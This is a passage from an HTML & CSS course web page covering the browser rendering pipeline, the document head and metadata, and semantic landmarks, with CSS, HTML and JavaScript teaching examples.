<!--
Source: html-css-course.html
Title: HTML & CSS Course | TechToday
Description: One complete HTML & CSS course — Basic covers the browser rendering pipeline, document skeleton, semantic landmarks, responsive media, accessible forms, cascade & specificity, box model, fluid sizing, color, typography, Flexbox, CSS Grid, media queries and transitions; Advanced covers HTML5 parsing, the accessibility tree & WCAG, keyboard focus management, native dialog/popover, inline SVG, @layer & @scope, :has(), formatting & stacking contexts, subgrid, container queries, anchor positioning, 3D transforms, scroll-driven animations & View Transitions, reflow/compositor performance, OKLCH color science, design tokens, CSS architecture, security, DevTools and defensive CSS.
Theme-color: #0b0d10
Stylesheets: html-css-study.css, ../../site-header.css
Scripts: html-css-viz.js, html-css-study.js
Back-href: html-css-courses.html
Back-label: HTML & CSS Courses
Footer: HTML & CSS Course
-->

Navigation: [TechToday](../../index.html) · [← HTML & CSS Courses](html-css-courses.html)

<a id="html-css-course"></a>

# HTML & CSS

HTML gives a document meaning and structure; CSS turns that tree of meaning into responsive geometry, color, typography, and motion. Start with **Basic** (16 topics) for the everyday mental models, layout engines, and responsive workflows you touch every week, then continue to **Advanced** (32 topics) for HTML5 parser internals, WCAG accessibility engineering, modern cascade control, formatting and stacking contexts, container queries, compositor performance, perceptual color, and production architecture. Expand any topic, solution approach, or animation to step through how the browser actually computes pixels.

> **Key idea**
>
> Almost every frustrating CSS bug disappears once you stop treating CSS as decorative paint and treat it as a **constraint solver operating on a semantic tree**. HTML defines *what* each node is for humans, keyboards, and assistive technology; CSS declares *rules and constraints* that the browser's layout engine resolves into exact boxes in a deterministic pipeline.

<a id="table-of-contents"></a>

## Table of Contents

**Basic**

1. [How Browsers Turn Markup into Pixels](#1-how-browsers-turn-markup-into-pixels)
2. [HTML Document Skeleton, Head & Metadata](#2-html-document-skeleton-and-metadata)
3. [Semantic Landmarks, Headings & Content Hierarchy](#3-semantic-landmarks-and-content-hierarchy)
4. [Links, Lists, Data Tables & Responsive Media](#4-links-lists-tables-and-media)
5. [Forms, Accessible Controls & Native Validation](#5-forms-inputs-and-native-validation)
6. [Selectors, Cascade, Specificity & Inheritance](#6-selectors-cascade-specificity-and-inheritance)
7. [The Box Model, `box-sizing` & Margin Collapse](#7-the-box-model-and-sizing)
8. [Sizing Units, Viewport Units & Fluid Math](#8-sizing-units-and-fluid-values)
9. [Colors, Gradients, Borders & Shadows](#9-colors-backgrounds-borders-and-shadows)
10. [Typography, Web Fonts & Text Layout](#10-typography-and-text-layout)
11. [Normal Flow, Display Modes & Positioning](#11-normal-flow-display-and-positioning)
12. [Flexbox: One-Dimensional Layout](#12-flexbox-one-dimensional-layout)
13. [CSS Grid: Two-Dimensional Layout](#13-css-grid-two-dimensional-layout)
14. [Responsive Design & Media Queries](#14-responsive-design-and-media-queries)
15. [Custom Properties, Pseudo-Classes & Transitions](#15-custom-properties-transitions-and-states)
16. [Basic Recap](#16-basic-recap)

**Advanced**

17. [HTML5 Parsing, Content Models & Error Recovery](#17-html-parsing-and-content-models)
18. [The Accessibility Tree, ARIA Rules & WCAG Semantics](#18-accessibility-tree-aria-and-wcag)
19. [Keyboard Navigation, Focus Traps & Roving `tabindex`](#19-keyboard-navigation-and-focus-management)
20. [Native Interactive Elements: `<dialog>`, Popover API & `<details>`](#20-native-dialog-popover-and-details)
21. [Advanced Forms: `ValidityState`, `:user-invalid`, `autocomplete` & Security](#21-advanced-forms-and-validation-lifecycle)
22. [Inline SVG Architecture, `viewBox` Coordinates & Vector Styling](#22-inline-svg-viewbox-and-styling)
23. [Cascade Layers (`@layer`), `@scope` & Zero-Specificity Architecture](#23-cascade-layers-and-scope)
24. [Relational Selectors (`:has()`), `An+B` Structural Queries & Pseudo-Elements](#24-relational-selectors-has-and-pseudo-elements)
25. [Formatting Contexts (BFC, IFC) & Stacking Context Internals](#25-formatting-contexts-and-stacking-contexts)
26. [Intrinsic Sizing (`min-content`, `max-content`, `fit-content`) & Logical Properties](#26-intrinsic-sizing-and-logical-properties)
27. [Advanced CSS Grid: `subgrid`, Named Lines & Breakout Layouts](#27-advanced-grid-subgrid-and-named-lines)
28. [Container Queries: Size (`@container`), `cqi` Units & Style Queries](#28-container-queries-size-and-style)
29. [CSS Anchor Positioning & Collision-Aware Overlays](#29-anchor-positioning-and-overlays)
30. [2D/3D Transforms, Perspective & Coordinate Spaces](#30-transforms-and-3d-perspective)
31. [`@keyframes`, `linear()`/`cubic-bezier()` Curves & `@starting-style` Discrete Transitions](#31-keyframe-animations-and-starting-style)
32. [Scroll-Driven Animations (`scroll()`, `view()`) & View Transitions API](#32-scroll-driven-animations-and-view-transitions)
33. [Filters, `backdrop-filter`, Blend Modes, `clip-path` & CSS Masks](#33-filters-blend-modes-clipping-and-masking)
34. [Rendering Pipeline Internals: Reflow, Repaint, Compositor Layers & FLIP](#34-rendering-pipeline-reflow-repaint-and-compositor)
35. [CSS Containment (`contain`), `content-visibility` & Core Web Vitals (CLS, LCP, INP)](#35-css-containment-and-core-web-vitals)
36. [Perceptual Color Spaces (`oklch`), Wide Gamut (`display-p3`), `color-mix()` & `light-dark()`](#36-perceptual-color-spaces-and-color-mix)
37. [Variable Fonts, Fluid Type Scales, OpenType Features & Subsetting](#37-variable-fonts-and-fluid-typography)
38. [`@property` Typed Custom Properties & Multi-Tier Design Token Systems](#38-typed-custom-properties-and-design-tokens)
39. [CSS Architecture at Scale: BEM, Utility-First, CSS Modules & Shadow DOM](#39-css-architecture-at-scale-and-shadow-dom)
40. [Print Stylesheets (`@media print`), Paged Media & `forced-colors` High Contrast](#40-print-stylesheets-and-forced-colors)
41. [HTML & CSS Security: XSS Surfaces, CSP, `:visited` Privacy & Clickjacking](#41-html-and-css-security-and-privacy)
42. [DevTools Mastery: Cascade Inspector, Grid/Flex Overlays, Layers & Paint Diagnostics](#42-devtools-mastery-for-html-and-css)
43. [Visual Regression, Automated/Manual a11y Auditing & `@supports` Strategy](#43-visual-regression-a11y-auditing-and-supports)
44. [Defensive CSS & Production Anti-Patterns](#44-defensive-css-and-anti-patterns)
45. [End-to-End Architecture Walkthrough: Accessible, Themeable App Shell](#45-end-to-end-responsive-app-shell)
46. [Cheat Sheet](#46-cheat-sheet)
47. [Pattern-Recognition & Decision Playbook](#47-pattern-recognition-playbook)
48. [Where to Go Next](#48-where-to-go-next)

---

<a id="basic"></a>

## Basic

The sixteen everyday foundations every web engineer uses weekly — from how the browser parses markup into painted pixels through semantic HTML, accessible forms, specificity, the box model, fluid units, Flexbox, CSS Grid, responsive media queries, and smooth transitions.

<a id="unit-1"></a>

## Unit 1 — Document Architecture & Semantic HTML

How browsers parse bytes into trees and why choosing the right HTML elements gives you accessibility, keyboard behaviour, SEO, and resilient structure for free.

---

<a id="1-how-browsers-turn-markup-into-pixels"></a>

## 1. How Browsers Turn Markup into Pixels

### Theory

- **60 Hz Frame Budget** `16.67 ms` <!-- great -->
- **120 Hz Frame Budget** `8.33 ms` <!-- ok -->
- **Compositor Fast Path** `transform / opacity` <!-- good -->
- **Full Reflow Trigger** `width / top / font-size` <!-- bad -->

When a browser receives an HTML response over the network, it does not "draw tags" directly onto the screen. Instead, it runs a deterministic six-stage **Critical Rendering Path** that converts raw UTF-8 bytes into two separate trees, merges only the visible nodes, solves geometry constraints, records paint commands, and composites GPU texture layers onto the display.

1. **DOM Construction (Bytes → Characters → Tokens → Nodes → DOM Tree):** The HTML parser streams bytes incrementally, tokenizes tags like `<main>` and `<p>`, and links parent/child `Element` and `Text` nodes into the **Document Object Model (DOM)** — plus a parallel **Accessibility Tree** for screen readers.
2. **CSSOM Construction (CSS Bytes → Rules → CSSOM Tree):** Every `<link rel="stylesheet">` and `<style>` block is parsed into the **CSS Object Model (CSSOM)**. Unlike HTML, CSS is **render-blocking**: the browser withholds first paint until the CSSOM is ready so users never see an unstyled flash of raw markup (FOUC).
3. **Render Tree (Style Resolution):** The engine walks the DOM and attaches computed styles from the CSSOM. Nodes that produce zero visual boxes — such as `<head>`, `<script>`, and any element with `display: none` — are **excluded** from the Render Tree, whereas `visibility: hidden` and `opacity: 0` elements **remain** in the Render Tree because they still occupy space.
4. **Layout (Reflow):** Starting from the viewport dimensions, the browser computes the exact `(x, y)` coordinates, `width`, and `height` of every box in the Render Tree.
5. **Paint (Rasterization Setup):** Boxes are converted into display lists of drawing instructions (backgrounds, text glyphs, borders, shadows) in strict stacking order, then rasterized into bitmap tiles.
6. **Composite:** Separate layers (created by fixed headers, video elements, 3D transforms, or `will-change`) are uploaded to the GPU and blended together at 60–120 frames per second.

#### Pipeline Invalidation Levels

1. **Full Pipeline (`Style → Layout → Paint → Composite`):** Mutating geometric properties (`width`, `height`, `margin`, `padding`, `top`, `left`, `font-size`) invalidates box sizes and forces neighboring or descendant boxes to reflow.
2. **Paint-Only (`Style → Paint → Composite`):** Mutating non-geometric visual properties (`color`, `background-color`, `box-shadow`, `outline`) skips Layout because box dimensions did not change, but still re-paints affected tiles.
3. **Compositor-Only (`Style → Composite`):** Mutating `transform` or `opacity` on a promoted layer skips **both** Layout and Paint, running directly on the compositor thread even if the main JavaScript thread is busy.

```text
Example 1: Critical Rendering Path & What Enters the Render Tree

HTML Stream:                      CSS Stream:
  <body>                            .banner { padding: 16px; }
    <h1 class="banner">Hi</h1>      .secret { display: none; }
    <p class="secret">Key</p>       .ghost  { visibility: hidden; }
    <span class="ghost">...</span>
  </body>

DOM Tree (all 3 children)  +  CSSOM  ==>  Render Tree:
  body                                      body
  ├── h1.banner                             ├── h1.banner  (included: 16px padding)
  ├── p.secret                              └── span.ghost (included: reserves box, skips glyph paint)
  └── span.ghost                            [p.secret omitted because display: none generates 0 boxes]
```

> **Analogy** 🎬
>
> **Picture it — theatre set production**
>
> **DOM** is the playwright's script listing every character and line. **CSSOM** is the costume and stage direction book. The **Render Tree** is the active cast onstage (`display: none` actors stay backstage; `visibility: hidden` actors stand in position wearing an invisibility cloak). **Layout** marks tape positions on the stage floor, **Paint** lights and dresses each flat, and **Composite** slides pre-painted backdrop panels across the stage on overhead tracks without rebuilding the set.

> **Interactive animation:** `t01-render-pipeline`

```javascript
// Estimate per-frame main-thread cost (in ms) based on invalidated pipeline stages
function estimateFrameMs(stages) {
    const stageCostMs = { style: 1.8, layout: 4.6, paint: 3.4, composite: 0.9 };
    return Number(stages.reduce((sum, stage) => sum + stageCostMs[stage], 0).toFixed(2));
}

// Animating `left` invalidates geometry -> triggers all 4 stages every frame
console.log(estimateFrameMs(["style", "layout", "paint", "composite"])); // 10.7

// Animating `transform: translateX()` skips layout and paint -> 4x cheaper
console.log(estimateFrameMs(["style", "composite"])); // 2.7
```

- **Strength — Incremental HTML streaming.** Browsers render top-of-page HTML chunks before the entire document finishes downloading, keeping Time to First Paint fast on slow networks.
- **Strength — GPU layer compositing.** Sliding a drawer with `transform: translateX()` stays smooth at 60–120 fps because zero boxes are re-measured or re-painted.
- **Weakness — CSS blocks rendering.** A bloated 400 KB monolithic stylesheet in `<head>` delays every pixel on screen until download and CSSOM parse complete.

> **Warning**
>
> Reading a geometric DOM property (`el.offsetWidth`, `el.getBoundingClientRect()`) immediately after mutating styles forces the browser to pause JavaScript and run a **Forced Synchronous Layout** right then. Inside a loop over 200 items, that turns one `4 ms` layout pass into `200` back-to-back reflows.

### Questions

1. Smooth Off-Canvas Drawer Animation Without Main-Thread Jank

```text
Scenario: A 280px sidebar drawer slides open on mobile when `.is-open` is toggled.
Constraint: Keep per-frame main-thread cost well under the 8.33ms (120Hz) budget on mid-range phones.
Compare animating `left: -280px -> 0` versus `transform: translateX(-100%) -> translateX(0)`.
```

#### 1. Baseline: Animating `left` Offset **Layout + Paint Every Frame**

Animating `left` mutates box geometry 60–120 times per second, forcing Layout and Paint invalidation on every intermediate step.

```html
<!-- Drawer markup toggled via class="drawer is-open" -->
<aside class="drawer is-open" aria-label="Filters">
    <h2>Product Filters</h2>
</aside>
<!-- Pipeline per frame: Style -> Layout (reflow) -> Paint -> Composite -->
```

```css
/* Baseline anti-pattern: animating physical `left` coordinates */
.drawer {
    position: fixed;
    top: 0;
    left: -280px;
    width: 280px;
    height: 100dvh;
    transition: left 240ms ease-out;
}

.drawer.is-open {
    left: 0;
}
/* Result: ~14-28 layout + paint passes during a 240ms transition; drops frames at 120Hz */
```

#### 2. Optimal: Compositor `transform: translateX()` **Compositor-Only Fast Path**

Keep the box's layout coordinates fixed at `left: 0` once, and shift its GPU texture using `transform: translateX(-100%)`.

```html
<!-- Identical accessible markup; zero layout invalidation during motion -->
<aside class="drawer is-open" aria-label="Filters">
    <h2>Product Filters</h2>
</aside>
<!-- Pipeline per frame: Style -> Composite (0 reflows, 0 repaints) -->
```

```css
/* Optimal approach: geometry stays fixed; GPU compositor translates the layer */
.drawer {
    position: fixed;
    inset: 0 auto 0 0;
    width: 280px;
    height: 100dvh;
    transform: translateX(-100%);
    transition: transform 240ms cubic-bezier(0.22, 1, 0.36, 1);
}

.drawer.is-open {
    transform: translateX(0);
}
/* Result: 0ms main-thread layout/paint during transition; locked 120fps motion */
```

> **Interactive animation:** `q01-drawer-pipeline`

2. Choosing Between `display: none`, `visibility: hidden`, and `opacity: 0`

```text
Scenario: You have three UI states inside a toolbar:
  1. An admin-only "Delete Tenant" button that non-admins must not see, tab to, or reserve space for.
  2. A status badge slot that must keep its 96px width reserved while temporarily blank so neighbor buttons do not shift.
  3. A tooltip fading out over 150ms while becoming non-clickable.
Determine which CSS property enters the Render Tree, Accessibility Tree, and Hit-Test target in each case.
```

#### 1. Baseline: Using `opacity: 0` Everywhere **Ghost Tab & Click Trap**

Setting `opacity: 0` alone hides pixels visually, but leaves the element in the Render Tree, in the keyboard Tab order, and active for mouse clicks!

```html
<!-- Buggy pattern: invisible button can still be clicked and tabbed into! -->
<div class="toolbar">
    <button class="btn-ghost-bug" type="button">Delete Tenant</button>
    <button type="button">Save Changes</button>
</div>
<!-- Bug outcome: pressing Tab focuses an invisible destructive button! -->
```

```css
/* Anti-pattern: visually transparent, yet still occupies layout, tab order, and pointer hit-testing */
.btn-ghost-bug {
    opacity: 0;
}
/* Render Tree: YES | Layout space: YES | Screen Reader: YES | Clickable: YES (dangerous!) */
```

#### 2. Optimal: Match Hiding Property to Tree Participation **Zero Ghost Interactions**

Use `display: none` (or the HTML `hidden` attribute) to strip a node from Render + Accessibility + Tab order; `visibility: hidden` to preserve layout geometry while disabling focus/clicks/a11y; and `opacity: 0` paired with `visibility: hidden` (or `pointer-events: none` + `inert`) for fade transitions.

```html
<!-- Each hiding mechanism matches its exact Render Tree and a11y requirement -->
<div class="toolbar">
    <button class="admin-only" type="button" hidden>Delete Tenant</button>
    <span class="status-slot is-muted">Synced</span>
    <div class="tooltip" role="tooltip">Saved to cloud</div>
</div>
<!-- Admin button: 0 boxes, skipped by Tab and screen readers -->
<!-- Status slot: 96px box preserved (0 CLS), skipped by screen readers when muted -->
```

```css
/* 1. Completely removed from Render Tree, layout, tab order, and screen readers */
.admin-only[hidden] {
    display: none;
}

/* 2. Stays in Render Tree to hold 96px layout slot, but skips glyph paint & a11y */
.status-slot {
    display: inline-block;
    inline-size: 96px;
}
.status-slot.is-muted {
    visibility: hidden;
}

/* 3. Fades on compositor while blocking ghost clicks when closed */
.tooltip {
    opacity: 0;
    visibility: hidden;
    pointer-events: none;
    transition: opacity 150ms ease, visibility 150ms ease;
}
.tooltip.is-visible {
    opacity: 1;
    visibility: visible;
    pointer-events: auto;
}
/* Summary: display:none -> 0 layout | visibility:hidden -> keeps box, 0 hit/a11y | opacity+visibility -> safe fade */
```

> **Interactive animation:** `q01-hiding-modes`

---

<a id="2-html-document-skeleton-and-metadata"></a>

## 2. HTML Document Skeleton, Head & Metadata

### Theory

- **Standards Mode Trigger** `<!DOCTYPE html>` <!-- great -->
- **Default Mobile Viewport** `~980px virtual` <!-- bad -->
- **Responsive Viewport** `width=device-width` <!-- good -->
- **Best App Script Mode** `<script defer>` <!-- great -->

Every HTML page begins with a small set of machine-facing declarations inside `<!DOCTYPE html>`, `<html lang="...">`, and `<head>`. Getting three lines wrong here silently breaks CSS box sizing (Quirks Mode), shrinks mobile pages to unreadable 980-pixel miniatures, corrupts non-ASCII characters, or blocks HTML parsing on external scripts.

1. **`<!DOCTYPE html>` Enforces Standards Mode:** Without a doctype on line 1, browsers fall back to 1999 **Quirks Mode**, altering table font inheritance, line-height sizing on inline images, and unitless CSS lengths.
2. **`<html lang="en">` Powers Screen Readers & Hyphenation:** Assistive technologies pick their pronunciation voice from `lang`, CSS `hyphens: auto` selects its syllable dictionary from `lang`, and `:lang()` selectors depend on it.
3. **`<meta charset="UTF-8">` Must Appear Within the First 1024 Bytes:** Placing it right after `<head>` prevents the parser from re-decoding the stream or falling prey to UTF-7 charset-sniffing attacks.
4. **`<meta name="viewport" content="width=device-width, initial-scale=1">`:** Tells mobile browsers to match `1` CSS pixel at `100%` zoom to the device's ideal CSS viewport width (e.g., `390px` on an iPhone) rather than rendering onto a fake `980px` desktop canvas and zooming out. Never add `maximum-scale=1` or `user-scalable=no`, which block pinch-to-zoom for low-vision users and fail WCAG 1.4.4.

#### Script & Resource Loading Strategies

1. **Plain `<script src="app.js">` (Parser-Blocking):** Halts HTML parsing immediately, downloads the script, executes it, and only then resumes building the DOM.
2. **`<script defer src="app.js">` (Parallel Fetch, Ordered Post-DOM Execution):** Downloads in parallel while HTML parses, preserves relative script order (`vendor.js` runs before `app.js`), and executes right after the full DOM is built, just before `DOMContentLoaded`. `<script type="module">` behaves like `defer` automatically.
3. **`<script async src="analytics.js">` (Parallel Fetch, Execute-As-Soon-As-Ready):** Downloads in parallel and interrupts HTML parsing the instant bytes arrive — great for independent analytics, unsafe when scripts depend on DOM nodes or each other's load order.
4. **Resource Hints (`preconnect`, `preload`):** `<link rel="preconnect" href="https://cdn.example.com">` completes DNS + TCP + TLS handshakes early; `<link rel="preload" href="/fonts/inter.woff2" as="font" type="font/woff2" crossorigin>` fetches critical late-discovered assets immediately without blocking parsing.

```text
Example 1: Timeline of <script>, <script async>, and <script defer>

Plain <script>:  [HTML Parse]----(PAUSE)[Fetch JS][Run JS]----[Resume HTML Parse]
<script async>:  [HTML Parse + Fetch JS]--(PAUSE)[Run JS]-----[Resume HTML Parse]  (order = fastest download wins!)
<script defer>:  [HTML Parse + Fetch JS in parallel..........][Run defer 1][Run defer 2][DOMContentLoaded]
```

> **Analogy** 📦
>
> **Picture it — assembling flat-pack furniture**
>
> `<head>` is the shipping label and tool checklist on the outside of the box (`charset`, `viewport`, stylesheets, fonts); `<body>` is the furniture inside. A plain `<script>` in `<head>` tells the carpenter to stop unpacking, drive across town for a custom bolt, and wait. `<script defer>` orders the bolt by courier while unpacking continues and bolts it on the moment every wooden panel is laid out.

> **Interactive animation:** `t02-script-loading`

```javascript
// Deterministic execution timeline for mixed blocking, async, and defer scripts
function scriptOrder(scripts) {
    const blocking = scripts.filter((s) => !s.async && !s.defer).map((s) => `${s.name}@parse`);
    const fastAsync = scripts
        .filter((s) => s.async)
        .sort((a, b) => a.fetchMs - b.fetchMs)
        .map((s) => `${s.name}@network`);
    const deferred = scripts.filter((s) => s.defer).map((s) => `${s.name}@beforeDOMContentLoaded`);
    return [...blocking, ...fastAsync, ...deferred];
}

const queue = [
    { name: "analytics.js", async: true, fetchMs: 40 },
    { name: "vendor.js", defer: true, fetchMs: 90 },
    { name: "app.js", defer: true, fetchMs: 25 },
    { name: "legacy.js", fetchMs: 50 },
];
console.log(JSON.stringify(scriptOrder(queue)));
// ["legacy.js@parse","analytics.js@network","vendor.js@beforeDOMContentLoaded","app.js@beforeDOMContentLoaded"]
```

- **Strength — `defer` eliminates `DOMContentLoaded` race bugs.** Because deferred scripts run after the entire DOM exists and maintain document order, `document.querySelector()` never returns `null` due to script placement in `<head>`.
- **Weakness — Overusing `<link rel="preload">` starves critical CSS.** Preloading ten non-critical images competes for bandwidth with render-blocking stylesheets and hurts First Contentful Paint.

> **Tip**
>
> When preloading a web font (`as="font"`), always include the `crossorigin` attribute even when the font is hosted on your own domain! Under the Fetch specification, CSS `@font-face` requests always use anonymous CORS mode, so omitting `crossorigin` on `<link rel="preload">` causes the browser to download the font **twice**.

### Questions

1. Production-Ready `<head>` That Avoids Quirks Mode, Double Font Fetches, and Blocking Scripts

```text
Scenario: Audit and fix a broken page header that:
  1. Omits <!DOCTYPE html> and lang.
  2. Disables pinch-to-zoom with user-scalable=no.
  3. Preloads a self-hosted WOFF2 font without crossorigin (causing duplicate downloads).
  4. Puts blocking <script src="/app.js"> before <body>, crashing on document.querySelector("#app").
```

#### 1. Baseline: Broken Legacy `<head>` **Quirks Mode + Double Fetch + Null Crash**

Missing doctype triggers Quirks Mode, `user-scalable=no` violates WCAG 1.4.4, missing `crossorigin` fetches the font twice, and synchronous `<script>` runs before `#app` exists.

```html
<!-- Broken document skeleton with 4 production defects -->
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1, user-scalable=no" />
    <link rel="preload" href="/fonts/geist.woff2" as="font" type="font/woff2" />
    <link rel="stylesheet" href="/styles.css" />
    <script src="/app.js"></script>
</head>
<body>
    <main id="app">Dashboard</main>
</body>
</html>
<!-- Defect 1: document.compatMode === "BackCompat" (Quirks Mode!) -->
<!-- Defect 2: WCAG 1.4.4 failure (zoom locked) -->
<!-- Defect 3: Network waterfall shows /fonts/geist.woff2 fetched 2x -->
<!-- Defect 4: app.js reads document.querySelector("#app") === null -->
```

```css
/* Even valid CSS behaves unpredictably when document.compatMode === "BackCompat" */
.panel {
    /* In Quirks Mode, certain table and inline-box sizing rules deviate from CSS2.1/CSS3 */
    max-width: 64rem;
    margin-inline: auto;
}
/* Computed compatMode without <!DOCTYPE html>: "BackCompat" */
```

#### 2. Optimal: Standards-Mode Accessible `<head>` **CSS1Compat + 1 Font Fetch + Safe DOM**

Add `<!DOCTYPE html>`, `<html lang="en">`, early UTF-8 `<meta charset>`, zoom-friendly viewport, `crossorigin` font preload, and `<script type="module">` (or `defer`).

```html
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1" />
    <meta name="theme-color" content="#0b0d10" />
    <title>Analytics Dashboard | Acme</title>
    <meta name="description" content="Real-time service latency, error budgets, and deployment health." />
    <link rel="icon" href="/favicon.svg" type="image/svg+xml" />
    <link rel="preload" href="/fonts/geist.woff2" as="font" type="font/woff2" crossorigin />
    <link rel="stylesheet" href="/styles.css" />
    <script type="module" src="/app.js"></script>
</head>
<body>
    <main id="app">Dashboard</main>
</body>
</html>
<!-- Verified: document.compatMode === "CSS1Compat" (Standards Mode) -->
<!-- Verified: /fonts/geist.woff2 fetched once; app.js executes after #app is parsed -->
```

```css
@font-face {
    font-family: "Geist";
    src: url("/fonts/geist.woff2") format("woff2");
    font-weight: 400 700;
    font-display: swap;
}

body {
    margin: 0;
    font-family: "Geist", system-ui, -apple-system, sans-serif;
}
/* Result: Zero FOUC, zero double-fetch, pinch-to-zoom intact, zero render-blocking JS */
```

> **Interactive animation:** `q02-head-audit`

2. Social Preview & Canonical URL Metadata (`og:*` and `rel="canonical"`)

```text
Scenario: Your article is reachable via both `/posts/css-grid` and `/posts/css-grid?utm_source=newsletter`.
Requirements:
  1. Consolidate search engine indexing onto one canonical URL so duplicate query strings do not split page rank.
  2. Provide rich Open Graph title, description, and 1200x630 preview card metadata for Slack/LinkedIn shares.
```

#### 1. Baseline: Title-Only Head Without Canonical or Open Graph **Split SEO + Blank Link Cards**

Without `rel="canonical"`, crawlers index tracking-parameter URLs separately; without `og:*` tags, chat apps scrape random body text or show blank thumbnails.

```html
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8" />
    <title>CSS Grid Guide</title>
</head>
</html>
<!-- Search index outcome: /posts/css-grid and /posts/css-grid?utm_source=... compete as duplicates -->
<!-- Slack/LinkedIn card: No preview image, truncated fallback snippet -->
```

```javascript
// Simulating crawler URL deduplication without vs with <link rel="canonical">
function resolveIndexKey(requestUrl, canonicalHref = null) {
    return canonicalHref || requestUrl;
}

console.log(resolveIndexKey("https://example.com/posts/css-grid?utm_source=news"));
// "https://example.com/posts/css-grid?utm_source=news"
```

#### 2. Optimal: Explicit Canonical Link + Complete Open Graph Contract **Unified Indexing + Rich Card**

Declare an absolute `<link rel="canonical">` alongside `og:title`, `og:description`, `og:url`, `og:image`, `og:image:width`, and `og:image:height`.

```html
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1" />
    <title>Complete CSS Grid Guide | TechToday</title>
    <meta name="description" content="Master explicit tracks, minmax(), auto-fit, and subgrid with visual examples." />
    <link rel="canonical" href="https://techtoday.example/posts/css-grid" />

    <!-- Open Graph social card contract (1200x630 1.91:1 aspect ratio) -->
    <meta property="og:type" content="article" />
    <meta property="og:title" content="Complete CSS Grid Guide" />
    <meta property="og:description" content="Master explicit tracks, minmax(), auto-fit, and subgrid." />
    <meta property="og:url" content="https://techtoday.example/posts/css-grid" />
    <meta property="og:image" content="https://techtoday.example/og/css-grid-1200x630.png" />
    <meta property="og:image:width" content="1200" />
    <meta property="og:image:height" content="630" />
</head>
</html>
<!-- Crawler outcome: All ?utm_* variants consolidate authority onto https://techtoday.example/posts/css-grid -->
```

```javascript
function resolveIndexKey(requestUrl, canonicalHref = null) {
    return canonicalHref || requestUrl;
}

console.log(
    resolveIndexKey(
        "https://techtoday.example/posts/css-grid?utm_source=news",
        "https://techtoday.example/posts/css-grid"
    )
);
// "https://techtoday.example/posts/css-grid"
```

---

<a id="3-semantic-landmarks-and-content-hierarchy"></a>

## 3. Semantic Landmarks, Headings & Content Hierarchy

### Theory

- **Page `<main>` Count** `1 visible` <!-- great -->
- **Heading Rank Skips (`h1 → h4`)** `0 allowed` <!-- good -->
- **Screen Reader Rotor Jump** `Landmarks + Headings` <!-- great -->
- **`<div>` Implicit Role** `generic (none)` <!-- bad -->

**Semantic HTML** means choosing tags for *what the content is*, never for how big or bold the browser draws it by default. Screen reader users rarely read a page top-to-bottom word-by-word; instead, they open a **Landmark & Heading Rotor** and jump directly to `main`, `navigation`, or `heading level 2`. A page built out of `<div class="header">` and `<div class="big-title">` renders identically to sighted mouse users while collapsing into an unlabeled soup of generic boxes for assistive tech, reader modes, and search crawlers.

1. **`<header>` (`banner` role when top-level):** Introduces the site or an interior `<article>`/`<section>`. Only a top-level page `<header>` becomes the site-wide `banner` landmark.
2. **`<nav>` (`navigation` role):** Wraps major navigation blocks. When a page has two `<nav>` elements (primary header nav + footer or breadcrumb nav), distinguish them with `aria-label="Primary"` and `aria-label="Breadcrumbs"`.
3. **`<main>` (`main` role):** Holds the unique central content of the document. There must be **at most one visible `<main>`** per page (any others must carry `hidden`), enabling screen readers and "Skip to main content" links to bypass repetitive menus immediately.
4. **`<article>` vs `<section>`:** Use `<article>` when the piece makes sense **syndicated standalone** in an RSS feed or share card (a blog post, product card, comment, or widget). Use `<section>` for a thematic chapter of a larger document that has its own heading (`<h2>`/`<h3>`). If you just need a layout wrapper for Flexbox or Grid, use a `<div>`!
5. **`<aside>` (`complementary` role) & `<footer>` (`contentinfo` role when top-level):** `<aside>` holds tangentially related content (table of contents, callout sidebar, related links); `<footer>` holds authorship, copyright, and secondary links.

#### Heading Outline & Text-Level Semantics

1. **Never Skip Heading Ranks for Font Size:** Move sequentially (`<h1>` → `<h2>` → `<h3>`). If an `<h2>` looks too large visually, change its CSS `font-size`, never its tag to `<h4>`.
2. **`<strong>` vs `<b>` and `<em>` vs `<i>`:** `<strong>` marks serious urgency or importance; `<em>` marks vocal stress emphasis that changes sentence meaning. `<b>` (keywords) and `<i>` (taxonomy terms, foreign phrases) are purely stylistic offsets without semantic importance.
3. **Domain-Specific Inline Tags:** `<time datetime="2026-12-11">Dec 11</time>` gives machines an ISO-8601 timestamp; `<code>`, `<kbd>`, and `<samp>` mark code, keyboard shortcuts, and program output; `<mark>` highlights search matches.

```text
Example 1: Landmark & Heading Tree Exposed to Assistive Technology

<body>
├── <header>                   --> Landmark: banner
│   └── <nav aria-label="Main"> --> Landmark: navigation ("Main")
├── <main id="main-content">   --> Landmark: main
│   ├── <h1>Release Notes</h1> --> Heading L1
│   ├── <article>              --> Role: article
│   │   ├── <h2>v2.4 Grid</h2> --> Heading L2
│   │   └── <time datetime="2026-12-11">Dec 11</time>
│   └── <aside aria-label="TOC"> --> Landmark: complementary ("TOC")
└── <footer>                   --> Landmark: contentinfo
```

> **Analogy** 🗺️
>
> **Picture it — highway signs vs unpainted asphalt**
>
> A `<div>`-only webpage is a city where every building, hospital, exit ramp, and street sign is painted the exact same grey with zero labels: drivers who already memorized the map can squint and guess, while GPS receivers and visitors are stranded. Semantic tags (`<nav>`, `<main>`, `<article>`, `<h1>`–`<h3>`) are standardized road signs that every browser, keyboard, reader view, and screen reader understands natively.

> **Interactive animation:** `t03-landmarks-tree`

```javascript
// Heading hierarchy linter: flags rank jumps greater than +1 (e.g. h1 -> h4)
function findHeadingSkips(levels) {
    const skips = [];
    for (let i = 1; i < levels.length; i++) {
        if (levels[i] - levels[i - 1] > 1) {
            skips.push(`h${levels[i - 1]}->h${levels[i]}`);
        }
    }
    return skips;
}

console.log(JSON.stringify(findHeadingSkips([1, 4, 2, 5])));    // ["h1->h4","h2->h5"]
console.log(JSON.stringify(findHeadingSkips([1, 2, 3, 2, 3]))); // []
```

- **Strength — Zero-JavaScript accessibility & Reader Mode.** Safari/Firefox Reader Mode and screen-reader landmark navigation work out of the box when `<main>`, `<article>`, and sequential headings are present.
- **Weakness — Unlabeled duplicate landmarks confuse navigation.** Putting five unlabeled `<nav>` or `<section>` elements on one page floods the landmark list with identical `"navigation"` entries unless distinct `aria-label` or `aria-labelledby` attributes are provided.

> **Interview**
>
